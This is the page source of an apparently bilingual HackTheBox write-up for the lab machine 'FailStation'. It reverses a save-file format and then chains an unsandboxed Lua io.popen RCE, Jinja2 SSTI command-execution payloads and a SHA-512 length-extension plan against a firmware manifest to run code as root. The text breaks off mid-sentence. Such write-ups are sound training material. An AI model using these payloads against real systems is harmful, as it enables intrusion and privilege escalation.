import Image from "next/image";
import { Terminal, Key, Network, Server, FileCode, Search, Lock } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";
import { SpoilerWrapper } from "@/components/SpoilerWrapper";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "FailStation | Writeup HTB | 0xbbuddha",
  description:
    "Writeup of FailStation (HackTheBox, Medium, Linux): reversing the Rust save client to reconstruct the FSSV format, unsandboxed Lua 5.4 RCE as www-data, a Jinja2 SSTI in the internal fs-leaderboard, and a SHA-512 length-extension on the firmware manifest signature to run post_install as root.",
};

export default function WriteupFailStationPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="FailStation"
        description={<T fr="Un parcours entièrement manuel : démonter le client de sauvegarde en Rust pour reconstruire son format FSSV, trouver le Lua sans sandbox derrière pour une RCE en www-data, pivoter via une SSTI Jinja2 dans le leaderboard interne vers fs-leaderboard, puis abuser d'une signature maison SHA512(key||manifest) sur les mises à jour firmware avec une length extension pour exécuter un script post-install en root." en="A full manual run: pull apart the Rust save client to rebuild its FSSV format, find the unsandboxed Lua behind it for RCE as www-data, pivot through a Jinja2 SSTI in the internal leaderboard to fs-leaderboard, then abuse a homemade SHA512(key||manifest) signature on firmware updates with a length-extension attack to run a post-install script as root." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "FailStation" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Medium" },
          { label: "OS", value: "Linux" },
          { label: "Date", value: "2026-12-21" },
        ]}
        logo={{ src: "/htb-failstation.png", alt: "FailStation HTB machine avatar" }}
      />

      <SpoilerWrapper
        machineName="FailStation"
        unlockCodeHash="294fa4cb7d236efc21030078857bbf9ba78b71c108a9a4d9959e300d16772f4b"
      >
      <article className="mt-8 space-y-10">
        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Vue d&apos;ensemble</>} en={<>Overview</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Cible : <code className="rounded bg-muted px-1">10.129.101.245</code>, vhosts <code className="rounded bg-muted px-1">failstation.htb</code> et <code className="rounded bg-muted px-1">fsn.failstation.htb</code>.</>} en={<>Target: <code className="rounded bg-muted px-1">10.129.101.245</code>, vhosts <code className="rounded bg-muted px-1">failstation.htb</code> and <code className="rounded bg-muted px-1">fsn.failstation.htb</code>.</>} /></li>
            <li><T fr={<>Chemin : RCE Lua (FSSV) &rarr; <code className="rounded bg-muted px-1">www-data</code> &rarr; SSTI Jinja2 &rarr; <code className="rounded bg-muted px-1">fs-leaderboard</code> &rarr; length extension SHA-512 &rarr; <code className="rounded bg-muted px-1">root</code>.</>} en={<>Path: Lua RCE (FSSV) &rarr; <code className="rounded bg-muted px-1">www-data</code> &rarr; Jinja2 SSTI &rarr; <code className="rounded bg-muted px-1">fs-leaderboard</code> &rarr; SHA-512 length extension &rarr; <code className="rounded bg-muted px-1">root</code>.</>} /></li>
            <li><T fr={<>Rien ne m&apos;a été donné. Le format FSSV, le sink Lua, la SSTI et le défaut de signature, je les ai tous trouvés en tâtonnant sur la box.</>} en={<>Nothing here was handed to me. The FSSV format, the Lua sink, the SSTI and the signature flaw were all found by poking at the box.</>} /></li>
            <li><T fr={<>user.txt et root.txt sont masqués (règle du site + ToS HTB).</>} en={<>user.txt and root.txt are masked (site rule + HTB ToS).</>} /></li>
          </ul>
          <figure className="mt-5">
            <Image
              src="/failstation-hero.png"
              alt="FailStation storefront homepage"
              width={1280}
              height={860}
              className="rounded-lg border border-border"
              priority
            />
            <figcaption className="mt-2 text-xs text-muted-foreground"><T fr={<>La vitrine <code className="rounded bg-muted px-1">failstation.htb</code>, une parodie de cloud gaming. La vraie surface, c&apos;est le client téléchargeable et le service de sauvegarde avec lequel il parle.</>} en={<>
              The <code className="rounded bg-muted px-1">failstation.htb</code> storefront, a cloud-gaming parody. The real surface is the downloadable client and the save service it talks to.
            </>} /></figcaption>
          </figure>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Terminal className="size-5 text-primary" /> 1. Recon</>} en={<>
            <Terminal className="size-5 text-primary" />
            1. Recon
          </>} /></h2>
          <CodeBlock title="nmap">
{`nmap -Pn -p- --min-rate 4000 10.129.101.245
nmap -sCV -p22,80 10.129.101.245`}
          </CodeBlock>
          <CodeBlock title="Output" result>
{`PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    nginx`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Deux ports, nginx devant deux vhosts, et c&apos;est le header <code className="rounded bg-muted px-1">Host</code> qui choisit lequel répond.</>} en={<>
            Two ports, nginx fronts two vhosts, and the <code className="rounded bg-muted px-1">Host</code> header picks which one answers.
          </>} /></p>
          <CodeBlock title="vhost split">
{`curl -sS -I http://failstation.htb/            # 200, text/html, 40367 bytes (storefront)
curl -sS -H 'Host: fsn.failstation.htb' http://10.129.101.245/`}
          </CodeBlock>
          <CodeBlock title="Output (fsn)" result>
{`FailStation Cloud Save Service.
Your saves run on our servers so your progress syncs everywhere.
Use the FailStation client to import and export saves.`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Donc <code className="rounded bg-muted px-1">failstation.htb</code> est la vitrine en Rust et <code className="rounded bg-muted px-1">fsn.failstation.htb</code> un validateur de sauvegardes qui me dit explicitement d&apos;utiliser le client pour importer et exporter les sauvegardes. Cette seule phrase est toute la piste : la surface d&apos;attaque, c&apos;est le fichier de sauvegarde, et le client sait le construire. J&apos;ai créé un compte pour avoir un cookie de session (<code className="rounded bg-muted px-1">fs_session</code>) et récupéré le client sur la vitrine.</>} en={<>
            So <code className="rounded bg-muted px-1">failstation.htb</code> is the Rust storefront and <code className="rounded bg-muted px-1">fsn.failstation.htb</code> is a save validator that explicitly tells me to use the client to import and export saves. That one sentence is the whole lead: the attack surface is the save file, and the client knows how to build it. I registered an account for a session cookie (<code className="rounded bg-muted px-1">fs_session</code>) and pulled the client off the storefront.
          </>} /></p>
          <CodeBlock title="account + client">
{`curl -c cookies.txt -H 'Content-Type: application/json' \\
  -d '{"name":"tester","email":"tester@local.htb","password":"Password123!"}' \\
  http://failstation.htb/api/signup          # -> {"name":"tester",...} + Set-Cookie fs_session

curl -o failstation-client http://failstation.htb/downloads/failstation-client
file failstation-client   # ELF 64-bit LSB pie executable, x86-64 (Rust)`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Search className="size-5 text-primary" /> 2. Reverse du client pour reconstruire le format de sauvegarde</>} en={<>
            <Search className="size-5 text-primary" />
            2. Reversing the client to rebuild the save format
          </>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Le format de sauvegarde n&apos;est documenté nulle part, alors je l&apos;ai sorti du binaire. <code className="rounded bg-muted px-1">strings</code> suffit à raconter presque tout : le magic, la vérification de version, les messages d&apos;erreur du parseur, et un bloc de clés de config <code className="rounded bg-muted px-1">seta ...</code> qui comptera beaucoup plus tard.</>} en={<>
            There is no documentation for the save format, so I pulled it out of the binary. <code className="rounded bg-muted px-1">strings</code> alone gives most of the story: the magic, the version check, the error messages the parser throws, and a block of <code className="rounded bg-muted px-1">seta ...</code> config keys that turn out to matter a lot later.
          </>} /></p>
          <CodeBlock title="strings failstation-client | grep -iE 'FSSV|save logic|seta|magic|chunk'" result>
{`-- FailStation Cloud save logic for
not an FSSV save (bad magic)
save is truncated
text chunk is not valid UTF-8
unsupported FSSV version
// FailStation Cloud profile
seta player_name "
seta profile_high_score
seta profile_slug "
seta player_uuid "
...
validated_score   error   title   blurb   price_cents`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Ensuite, <code className="rounded bg-muted px-1">objdump -d</code> sur le sérialiseur et quelques uploads de test comparés aux réponses du serveur fixent le découpage. Le parseur lit un magic de 4 octets, une version de 2 octets, puis des chunks préfixés par leur longueur. Le tag 5 est spécial : il n&apos;a pas de champ longueur, donc tout ce qui suit est lu jusqu&apos;à EOF (c&apos;est ce que vérifie <code className="rounded bg-muted px-1">save is truncated</code>).</>} en={<>
            From there, <code className="rounded bg-muted px-1">objdump -d</code> on the serializer plus a few test uploads diffed against the server replies pin down the framing. The parser reads a 4-byte magic, a 2-byte version, then length-prefixed chunks. Tag 5 is special: it has no length field, so everything after it is read to EOF (that is what <code className="rounded bg-muted px-1">save is truncated</code> guards against).
          </>} /></p>
          <CodeBlock title="FSSV layout (reconstructed)">
{`"FSSV" | 02 00 | chunks...
chunk = 1-byte tag | 4-byte little-endian length | payload

tag 1 = slug (e.g. "flapital")
tag 2 = score (int64 LE)
tag 5 = save logic   <-- no length field, read to EOF`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>La chaîne <code className="rounded bg-muted px-1">-- FailStation Cloud save logic for</code> est un préfixe de commentaire, et le mot &quot;logic&quot; à côté d&apos;un fichier de sauvegarde, c&apos;est un signal d&apos;alarme. J&apos;ai construit une trame FSSV minimale en Python et envoyé le corps le plus simple possible dans le tag 5.</>} en={<>
            The <code className="rounded bg-muted px-1">-- FailStation Cloud save logic for</code> string is a comment prefix, and the word &quot;logic&quot; next to a save file is a red flag. I built a minimal FSSV frame in Python and sent the simplest possible body in tag 5.
          </>} /></p>
          <CodeBlock title="tag 5 = return { score = 999 }">
{`body = b'FSSV\\x02\\x00' + chunk(1,b'flapital') + chunk(2,pack('<q',123)) \\
       + b'\\x05' + b'return { score = 999 }\\n'
# POST /api/saves/flapital   Host: fsn.failstation.htb`}
          </CodeBlock>
          <CodeBlock title="Output" result>
{`{"slug":"flapital","validated_score":999,"stored_bytes":...}`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Le serveur m&apos;a renvoyé mon nombre comme <code className="rounded bg-muted px-1">validated_score</code>. Il a <em>exécuté</em> mon <code className="rounded bg-muted px-1">return</code>. Le tag 5 est du script côté serveur, pas des données.</>} en={<>
            The server returned my number as <code className="rounded bg-muted px-1">validated_score</code>. It <em>ran</em> my <code className="rounded bg-muted px-1">return</code>. Tag 5 is server-side script, not data.
          </>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Server className="size-5 text-primary" /> 3. C&apos;est du Lua, et rien n&apos;en a été retiré</>} en={<>
            <Server className="size-5 text-primary" />
            3. It is Lua, and nothing was taken out of it
          </>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Question suivante : quel interpréteur, et à quel point il est verrouillé. J&apos;ai remarqué que les erreurs Lua reviennent telles quelles dans le champ JSON <code className="rounded bg-muted px-1">error</code>, donc <code className="rounded bg-muted px-1">error()</code> devient une primitive de lecture et je peux interroger le runtime directement.</>} en={<>
            Next question: which interpreter, and how locked down. I noticed Lua errors come straight back in the JSON <code className="rounded bg-muted px-1">error</code> field, so <code className="rounded bg-muted px-1">error()</code> becomes a read primitive and I can interrogate the runtime directly.
          </>} /></p>
          <CodeBlock title={<T fr="sonder le runtime via error()" en="probing the runtime through error()" />}>
{`error(_VERSION)
error(type(os)..","..type(io)..","..type(debug)..",io.popen="..type(io.popen))
local t={} for k,v in pairs(_G) do t[#t+1]=k end; error(table.concat(t,","))`}
          </CodeBlock>
          <CodeBlock title="Output" result>
{`Lua 5.4
table,table,table,io.popen=function
_G,_VERSION,assert,collectgarbage,coroutine,debug,dofile,error,getmetatable,io,
ipairs,load,loadfile,math,next,os,package,pairs,pcall,print,...,require,save,...`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Lua 5.4, et la bibliothèque standard est complète : <code className="rounded bg-muted px-1">os</code>, <code className="rounded bg-muted px-1">io</code>, <code className="rounded bg-muted px-1">package</code>, <code className="rounded bg-muted px-1">debug</code>, <code className="rounded bg-muted px-1">dofile</code>, <code className="rounded bg-muted px-1">loadfile</code>, <code className="rounded bg-muted px-1">require</code>. Aucune sandbox. <code className="rounded bg-muted px-1">io.popen</code> est une fonction, donc je lance une commande et je relis le résultat par le même canal d&apos;erreur.</>} en={<>
            Lua 5.4, and the standard library is fully present: <code className="rounded bg-muted px-1">os</code>, <code className="rounded bg-muted px-1">io</code>, <code className="rounded bg-muted px-1">package</code>, <code className="rounded bg-muted px-1">debug</code>, <code className="rounded bg-muted px-1">dofile</code>, <code className="rounded bg-muted px-1">loadfile</code>, <code className="rounded bg-muted px-1">require</code>. No sandbox at all. <code className="rounded bg-muted px-1">io.popen</code> is a function, so I run a command and read the result back through the same error channel.
          </>} /></p>
          <CodeBlock title="tag 5 = RCE">
{`local h = io.popen("id 2>&1")
local o = h:read("a")
h:close()
error(o)`}
          </CodeBlock>
          <CodeBlock title="Output" result>
{`uid=33(www-data) gid=33(www-data) groups=33(www-data)
failstation
Linux failstation 6.12.121+deb13-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Network className="size-5 text-primary" /> 4. Regarder à l&apos;intérieur</>} en={<>
            <Network className="size-5 text-primary" />
            4. Looking inward
          </>} /></h2>
          <CodeBlock title="io.popen('ss -ltnp')" result>
{`LISTEN 127.0.0.1:8080   # failstation (main app)
LISTEN 127.0.0.1:8081   users:(("fsn",pid=1880))
LISTEN 127.0.0.1:9000   # fs-leaderboard (Flask)
LISTEN 127.0.0.1:3306   # MariaDB`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Puis la carte des permissions, qui dessine à l&apos;avance le chemin jusqu&apos;à root :</>} en={<>
            Then the permission map, which is basically the route to root laid out in advance:
          </>} /></p>
          <CodeBlock title={<T fr="ls -la sur les chemins intéressants" en="ls -la on the interesting paths" />} result>
{`-rw-r--r-- root root 3153920  /opt/failstation/firmware/firmware-14.10.fsup
-rwxr-xr-x root root    4215  /usr/local/sbin/fw-verify
drwxrwxr-x root fs-svcs       /var/lib/failstation/updates/incoming
-rw-r----- fs-leaderboard     /home/fs-leaderboard/user.txt`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>En <code className="rounded bg-muted px-1">www-data</code>, je peux lire le bundle firmware et le vérificateur, mais pas le flag user, et je ne peux pas écrire dans <code className="rounded bg-muted px-1">incoming</code>. Le compte suivant est <code className="rounded bg-muted px-1">fs-leaderboard</code> : il possède le flag et il est dans le groupe <code className="rounded bg-muted px-1">fs-svcs</code>, qui <em>peut</em> écrire dans <code className="rounded bg-muted px-1">incoming</code>. Le service sur le port <code className="rounded bg-muted px-1">9000</code> est le moyen de devenir ce compte.</>} en={<>
            As <code className="rounded bg-muted px-1">www-data</code> I can read the firmware bundle and the verifier, but not the user flag, and I cannot write into <code className="rounded bg-muted px-1">incoming</code>. The next account is <code className="rounded bg-muted px-1">fs-leaderboard</code>: it owns the flag and it is in the <code className="rounded bg-muted px-1">fs-svcs</code> group, which <em>can</em> write into <code className="rounded bg-muted px-1">incoming</code>. The service on <code className="rounded bg-muted px-1">9000</code> is the way to become it.
          </>} /></p>
          <CodeBlock title="curl 127.0.0.1:9000/" result>
{`{"endpoints":["/api/v1/top"],"note":"internal use only","service":"fs-leaderboard","version":"2.4"}`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Key className="size-5 text-primary" /> 5. Trouver la SSTI, à la dure</>} en={<>
            <Key className="size-5 text-primary" />
            5. Finding the SSTI, the slow way
          </>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Le leaderboard construit chaque ligne sous la forme <code className="rounded bg-muted px-1">#1 NAME &mdash; SCORE pts</code>. Si NAME est réinjecté dans un template, j&apos;ai une injection, mais il fallait d&apos;abord comprendre d&apos;où vient NAME. Mes premières hypothèses étaient fausses. Définir le nom via le tag 3 ne fait rien :</>} en={<>
            The leaderboard builds each row as <code className="rounded bg-muted px-1">#1 NAME &mdash; SCORE pts</code>. If NAME is reflected into a template I have an injection, but first I had to figure out where NAME even comes from. My first guesses were wrong. Setting the name through tag 3 does nothing:
          </>} /></p>
          <CodeBlock title={<T fr="nom via le tag 3, le lua renvoie le score" en="name via tag 3, lua returns the score" />}>
{`tag3 = 'seta player_name "ZETA_TAG3"'
tag5 = 'return { score = 1500010 }'`}
          </CodeBlock>
          <CodeBlock title="/api/v1/top" result>
{`#1 Anonymous — 1500010 pts`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Toujours <code className="rounded bg-muted px-1">Anonymous</code>. Pareil en renvoyant <code className="rounded bg-muted px-1">player_name</code> depuis la table Lua, et avec les tags 0, 4, 6 et 7. Ce qui marche vraiment, c&apos;est le préfixe de config du tag 5 : le parseur garde les lignes <code className="rounded bg-muted px-1">seta ...</code> du début et traite la première ligne qui n&apos;est pas de la config comme le début du Lua. Ça colle avec les chaînes <code className="rounded bg-muted px-1">seta player_name</code> vues dans le client.</>} en={<>
            Still <code className="rounded bg-muted px-1">Anonymous</code>. Same for returning <code className="rounded bg-muted px-1">player_name</code> from the Lua table, and for tags 0, 4, 6 and 7. What actually works is the config prefix of tag 5: the parser keeps leading <code className="rounded bg-muted px-1">seta ...</code> lines and treats the first non-config line as the start of the Lua. That matches the <code className="rounded bg-muted px-1">seta player_name</code> strings I saw in the client.
          </>} /></p>
          <CodeBlock title={<T fr="préfixe de config, puis le lua" en="config prefix, then lua" />}>
{`seta player_name "ALICE"
return { score = 1500004 }`}
          </CodeBlock>
          <CodeBlock title="/api/v1/top" result>
{`#1 ALICE — 1500004 pts`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Place aux tests d&apos;injection. <code className="rounded bg-muted px-1">{"${7*7}"}</code> reste littéral, <code className="rounded bg-muted px-1">{"{{7*7}}"}</code> devient 49, et <code className="rounded bg-muted px-1">{"{{config}}"}</code> affiche un objet Flask <code className="rounded bg-muted px-1">Config</code>. C&apos;est donc du Jinja2, côté serveur, dans une app Flask.</>} en={<>
            Now the injection tests. <code className="rounded bg-muted px-1">{"${7*7}"}</code> stays literal, <code className="rounded bg-muted px-1">{"{{7*7}}"}</code> becomes 49, and <code className="rounded bg-muted px-1">{"{{config}}"}</code> dumps a Flask <code className="rounded bg-muted px-1">Config</code> object. So it is Jinja2, server-side, in a Flask app.
          </>} /></p>
          <CodeBlock title="three names, three results (entries[0].line)" result>
{`seta player_name "\${7*7}"    ->  #1 \${7*7} — ... pts        (literal, not generic)
seta player_name "{{7*7}}"   ->  #1 49 — ... pts            (Jinja renders)
seta player_name "{{config}}"->  #1 <Config {'DEBUG': False, ...,
                                 'SECRET_KEY': None, ...}> — ... pts`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Le gadget est <code className="rounded bg-muted px-1">{"{{lipsum.__globals__.os.popen('...').read()}}"}</code>. Trois contraintes ont décidé de la façon de l&apos;utiliser, et je me suis heurté aux trois :</>} en={<>
            The gadget is <code className="rounded bg-muted px-1">{"{{lipsum.__globals__.os.popen('...').read()}}"}</code>. Three constraints shaped how I had to use it, and I hit all three by hand:
          </>} /></p>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<><strong>Sortie non vide = HTTP 500.</strong> Un simple <code className="rounded bg-muted px-1">id</code> renvoie 500, parce que la sortie sur plusieurs lignes casse le rendu de la ligne. Un <code className="rounded bg-muted px-1">touch</code> renvoie 200. Chaque payload doit donc laisser stdout vide et déposer son résultat dans un fichier.</>} en={<><strong>Non-empty output = HTTP 500.</strong> A bare <code className="rounded bg-muted px-1">id</code> returns 500 because the multi-line output breaks the row render. A <code className="rounded bg-muted px-1">touch</code> returns 200. So every payload has to leave stdout empty and drop its work in a file.</>} /></li>
            <li><T fr={<><strong>Le nom du joueur a une longueur maximale côté fsn.</strong> Tout ce qui est long (ma première tentative encodait la commande en chaîne <code className="rounded bg-muted px-1">chr()+chr()</code>) revient avec <code className="rounded bg-muted px-1">{`{"error":"The save server failed. As advertised."}`}</code>. Payloads courts uniquement.</>} en={<><strong>The player name has a hard length cap on the fsn side.</strong> Anything long (my first attempt encoded the command as a <code className="rounded bg-muted px-1">chr()+chr()</code> chain) comes back as <code className="rounded bg-muted px-1">{`{"error":"The save server failed. As advertised."}`}</code>. Short payloads only.</>} /></li>
            <li><T fr={<><strong>PrivateTmp.</strong> J&apos;ai écrit un helper dans <code className="rounded bg-muted px-1">/tmp</code> et demandé à la SSTI de l&apos;exécuter : fichier introuvable. Les deux services tournent sous systemd avec <code className="rounded bg-muted px-1">PrivateTmp</code>, donc <code className="rounded bg-muted px-1">/tmp</code>, <code className="rounded bg-muted px-1">/var/tmp</code> et <code className="rounded bg-muted px-1">/dev/shm</code> sont propres à chaque service.</>} en={<><strong>PrivateTmp.</strong> I wrote a helper to <code className="rounded bg-muted px-1">/tmp</code> and had the SSTI run it: file not found. The two services run under systemd with <code className="rounded bg-muted px-1">PrivateTmp</code>, so <code className="rounded bg-muted px-1">/tmp</code>, <code className="rounded bg-muted px-1">/var/tmp</code> and <code className="rounded bg-muted px-1">/dev/shm</code> are per-service.</>} /></li>
          </ul>
          <CodeBlock title="PrivateTmp proof">
{`# as www-data
echo marker > /dev/shm/from_www

# SSTI runs as fs-leaderboard, returns 200
{{lipsum.__globals__.os.popen('cat /dev/shm/from_www').read()}}

# the file fs-leaderboard writes never appears on the www-data side -> separate mounts`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>La solution aux trois : garder des payloads minuscules et faire parler les deux comptes en loopback au lieu de partager des fichiers. Cette idée porte tout le reste de la box.</>} en={<>
            The way around all three: keep payloads tiny and make the two accounts talk over the loopback instead of sharing files. That idea carries the rest of the box.
          </>} /></p>

          <h3 className="mt-6 font-mono font-semibold text-primary"><T fr={<>user.txt</>} en={<>user.txt</>} /></h3>
          <p className="text-muted-foreground"><T fr={<><code className="rounded bg-muted px-1">incoming</code> est inscriptible par le groupe <code className="rounded bg-muted px-1">fs-svcs</code> et lisible par tous, donc il sert aussi de boîte aux lettres entre les deux comptes. Un simple <code className="rounded bg-muted px-1">cp</code> arrivait illisible pour www-data (umask de fs-leaderboard), alors j&apos;ai utilisé <code className="rounded bg-muted px-1">install -m644</code> pour forcer les droits.</>} en={<>
            <code className="rounded bg-muted px-1">incoming</code> is group-writable for <code className="rounded bg-muted px-1">fs-svcs</code> and world-readable, so it doubles as a drop box between the two accounts. A plain <code className="rounded bg-muted px-1">cp</code> landed unreadable to www-data (fs-leaderboard&apos;s umask), so I used <code className="rounded bg-muted px-1">install -m644</code> to force the mode.
          </>} /></p>
          <CodeBlock title={<T fr="SSTI (stdout vide), puis relecture en www-data" en="SSTI (empty stdout), then read back as www-data" />}>
{`{{lipsum.__globals__.os.popen('install -m644 /home/fs-leaderboard/user.txt /var/lib/failstation/updates/incoming/u').read()}}

curl 127.0.0.1:9000/api/v1/top >/dev/null   # fire the render
cat /var/lib/failstation/updates/incoming/u`}
          </CodeBlock>
          <CodeBlock title="user.txt" result>
{`REDACTED`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><FileCode className="size-5 text-primary" /> 6. Root : fw-verify et une length extension SHA-512</>} en={<>
            <FileCode className="size-5 text-primary" />
            6. Root: fw-verify and a SHA-512 length extension
          </>} /></h2>
          <p className="text-muted-foreground"><T fr={<><code className="rounded bg-muted px-1">fw-verify</code> est lisible par tous, donc je l&apos;ai lu. Une surveillance incron le lance en <strong>root</strong> dès qu&apos;un <code className="rounded bg-muted px-1">.fsup</code> arrive dans <code className="rounded bg-muted px-1">incoming</code>. En le lisant attentivement, quatre erreurs distinctes s&apos;empilent.</>} en={<>
            <code className="rounded bg-muted px-1">fw-verify</code> is world-readable, so I read it. An incron watch runs it as <strong>root</strong> whenever a <code className="rounded bg-muted px-1">.fsup</code> lands in <code className="rounded bg-muted px-1">incoming</code>. Reading it carefully, four separate mistakes stack up.
          </>} /></p>
          <CodeBlock title="/usr/local/sbin/fw-verify (excerpt)">
{`with open(KEY_FILE, "rb") as f:
    key = f.read().strip()                              # /etc/failstation/update.key, os.urandom(16)

def jget(data, field):
    last_brace = data.rfind(b'{')                       # reads the LAST json object
    return json.loads(data[last_brace:]).get(field, "")

def read_file(path, mode):
    return f.read().strip() if "r" in mode else f.read()   # .strip() on the manifest

manifest = read_file(".../manifest.json", "rb")
want = hashlib.sha512(key + manifest).hexdigest()       # secret-prefix, NOT hmac
if not hmac.compare_digest(manifest_sig, want): sys.exit(1)

# firmware is checked with a real HMAC (cannot forge) -> keep it as-is
want = hmac.new(key, fw_data, hashlib.sha512).hexdigest()

post_install = jget(manifest, "post_install")
if post_install != "":
    path = os.path.join(tmp, post_install)
    os.chmod(path, 0o755)
    os.spawnv(os.P_NOWAIT, path, [path])                # executed as root`}
          </CodeBlock>
          <ol className="mt-2 list-inside list-decimal space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>La signature du manifest est <code className="rounded bg-muted px-1">SHA512(key || manifest)</code>, un MAC à préfixe secret, pas un HMAC. C&apos;est la cible type d&apos;une attaque par length extension sur un hash Merkle-Damg&aring;rd.</>} en={<>The manifest signature is <code className="rounded bg-muted px-1">SHA512(key || manifest)</code>, a secret-prefix MAC, not HMAC. That is the textbook target for a length-extension attack on a Merkle-Damg&aring;rd hash.</>} /></li>
            <li><T fr={<>La clé fait 16 octets. Le commentaire dit même <code className="rounded bg-muted px-1">os.urandom(16)</code>, et je n&apos;ai jamais besoin de la clé elle-même, seulement de sa longueur.</>} en={<>The key is 16 bytes. The comment even says <code className="rounded bg-muted px-1">os.urandom(16)</code>, and I never need the key itself, only its length.</>} /></li>
            <li><T fr={<>Le manifest est lu à travers <code className="rounded bg-muted px-1">.strip()</code>, donc le message signé fait 98 octets, pas les 99 du fichier.</>} en={<>The manifest is read through <code className="rounded bg-muted px-1">.strip()</code>, so the signed message is 98 bytes, not the 99 on disk.</>} /></li>
            <li><T fr={<><code className="rounded bg-muted px-1">jget</code> part de la <em>dernière</em> <code className="rounded bg-muted px-1">{`{`}</code>, donc un second objet JSON ajouté au manifest l&apos;emporte et définit <code className="rounded bg-muted px-1">post_install</code>, qui s&apos;exécute en root.</>} en={<><code className="rounded bg-muted px-1">jget</code> keys off the <em>last</em> <code className="rounded bg-muted px-1">{`{`}</code>, so a second JSON object appended to the manifest wins and sets <code className="rounded bg-muted px-1">post_install</code>, which runs as root.</>} /></li>
          </ol>
          <p className="text-muted-foreground"><T fr={<>Le blob firmware, lui, utilise un vrai HMAC, que je ne peux pas forger. Pas grave : je garde le <code className="rounded bg-muted px-1">firmware</code> et le <code className="rounded bg-muted px-1">firmware.signature</code> d&apos;origine et je ne retravaille que le manifest.</>} en={<>
            The firmware blob itself uses a real HMAC, which I cannot forge. Fine: I keep the original <code className="rounded bg-muted px-1">firmware</code> and <code className="rounded bg-muted px-1">firmware.signature</code> and only rework the manifest.
          </>} /></p>
          <CodeBlock title={<T fr="bundle d&apos;origine (lu sur la box)" en="original bundle (read on the box)" />} result>
{`manifest.json       99 bytes  (98 after .strip())
manifest.signature  98b8134ebf34282771a5c2314e2eeac9436f25a2...  (sha512 hex)
firmware            3145728 bytes
firmware.signature  hmac-sha512 of firmware

manifest = {"name": "FailStationOS", "version": "14.10",
            "fw_verification": "deprecated", "post_install": ""}`}
          </CodeBlock>
          <h3 className="mt-6 font-mono font-semibold text-primary"><T fr={<>Le calcul de la length extension</>} en={<>The length-extension math</>} /></h3>
          <p className="text-muted-foreground"><T fr={<>SHA-512 est un Merkle-Damg&aring;rd avec des blocs de 128 octets et un champ longueur de 16 octets. Le condensat publié <em>est</em> l&apos;état interne après avoir haché <code className="rounded bg-muted px-1">key || manifest</code> et son padding. Si je connais la longueur de ce message, je peux reprendre cet état et continuer à hacher mon propre suffixe, sans jamais voir la clé.</>} en={<>
            SHA-512 is Merkle-Damg&aring;rd with a 128-byte block and a 16-byte length field. The published digest <em>is</em> the internal state after hashing <code className="rounded bg-muted px-1">key || manifest</code> plus its padding. If I know the length of that message, I can set the state and keep hashing my own suffix, without ever seeing the key.
          </>} /></p>
          <CodeBlock title={<T fr="calcul du padding pour L = 16 + 98 = 114" en="padding arithmetic for L = 16 + 98 = 114" />}>
{`block = 128 bytes, length field = 16 bytes
pad = 0x80, then zeros, then the bit-length over 128 bits (big-endian)
zeros = (112 - (114 + 1)) % 128 = 125
glue  = 1 + 125 + 16 = 142 bytes
114 + 142 = 256 = 2 full SHA-512 blocks`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>J&apos;ai réimplémenté SHA-512 pour pouvoir repartir du condensat publié, étendre au-delà de <code className="rounded bg-muted px-1">key || manifest</code> (inconnu), et ajouter un suffixe JSON à plat. Le padding de jonction tombe entre le manifest d&apos;origine et mon suffixe, et <code className="rounded bg-muted px-1">{"rfind('{')"}</code> parse mon objet final. Un auto-test avec une clé aléatoire prouve l&apos;extension avant de toucher la cible.</>} en={<>
